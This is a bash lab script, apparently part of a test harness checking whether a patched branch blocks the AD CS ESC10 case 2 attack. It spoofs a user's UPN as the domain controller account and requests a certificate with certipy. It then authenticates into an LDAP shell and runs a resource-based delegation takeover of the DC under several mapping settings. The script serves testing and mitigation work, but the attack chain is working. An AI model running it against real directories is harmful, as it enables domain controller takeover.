#!/usr/bin/env bash
# Item 72 continuation: ESC10 case 2 with a NO-extension certificate (ESC9
# template), which is the shape that lets the machine UPN drive the Schannel
# mapping. Compare with the SID-bearing case 2 negative in 72b2.
set -uo pipefail
BR="${BR:-patched-2762}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/72b3-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
push "$DC01_NAME" r3/ps/r3-22-dc-upn.ps1
push "$DC01_NAME" r3/ps/r3-23-dc-template-flag.ps1
: > "$OUT/run.log"
upn() { local a="$1" t="$2" u="${3:-administrator@lab.local}"; gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-22-dc-upn.ps1' -Action '$a' -User alice -Upn '$u' -Tag '$t'" | tail -4; pull "$DC01_NAME" "C:\\lab\\export\\r3-upn-$t.txt" "$OUT/upn-$t.txt"; }
tplflag() { local a="$1" t="$2"; gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-23-dc-template-flag.ps1' -Template ESC9-NoSecExt -Action '$a' -Tag '$t'" | tail -4; pull "$DC01_NAME" "C:\\lab\\export\\r3-tplflag-$t.txt" "$OUT/tplflag-$t.txt"; }
wait_warm() { local d=$(( $(date +%s) + 2400 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do i=$((i+1))
    kali "rm -f wtest.pfx; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out wtest > wtest-req.txt 2>&1; echo RC=\$? >> wtest-req.txt"
    kali "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1 && return 0
    sleep 60; done; return 1; }

wait_warm || log "warm wait failed"
tplflag show 72b3-flag | tee -a "$OUT/run.log"
log "set alice UPN to DC01\$ and request ESC9-NoSecExt (no extension)"
upn set 72b3-c2 'DC01$@lab.local' | tee -a "$OUT/run.log"
for i in 1 2 3; do
    req_tpl esc10c2b ESC9-NoSecExt
    kali "grep -q 'Successfully requested certificate' esc10c2b-req.txt" >/dev/null 2>&1 && break
    sleep 60
done
upn restore 72b3-c2r | tee -a "$OUT/run.log"
cert_inspect esc10c2b
kali "openssl x509 -in esc10c2b.pem -noout -subject -ext subjectAltName" | tee -a "$OUT/run.log"
kali "cat esc10c2b-carrier.txt" | tee -a "$OUT/run.log"

for cmm in 0x4 0x1F 0x18; do
    set_dc 2 "$cmm" "72b3-$cmm" | tail -4 | tee -a "$OUT/run.log"
    kali "printf 'whoami\\nset_rbcd DC01\$\\nexit\\n' | timeout 150 certipy auth -pfx esc10c2b.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-esc10c2b-$cmm.txt 2>&1; echo RC=\$? >> ldap-esc10c2b-$cmm.txt"
    log "  CMM $cmm: $(kali "grep -aE 'u:LAB|Authenticated|Failed|RBCD|error' ldap-esc10c2b-$cmm.txt | head -3 | tr '\n' ' '")"
done
set_dc 2 0x18 72b3-restore >/dev/null 2>&1
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item72b3 ESC10 case 2, no-extension cert, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- flag ---"; grep -aE 'enroll_flag' "$OUT/tplflag-72b3-flag.txt" 2>/dev/null
  echo "--- SAN / carriers ---"; openssl x509 -in "$OUT/kali/esc10c2b.pem" -noout -subject -ext subjectAltName 2>/dev/null; cat "$OUT/kali/esc10c2b-carrier.txt" 2>/dev/null
  for c in 0x4 0x1F 0x18; do echo "--- CMM $c ---"; grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-72b3-$c.txt" 2>/dev/null; grep -aE 'u:LAB|Authenticated|Failed|RBCD|error|RC=' "$OUT/kali/ldap-esc10c2b-$c.txt" 2>/dev/null | head -6; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM72B3_DONE"
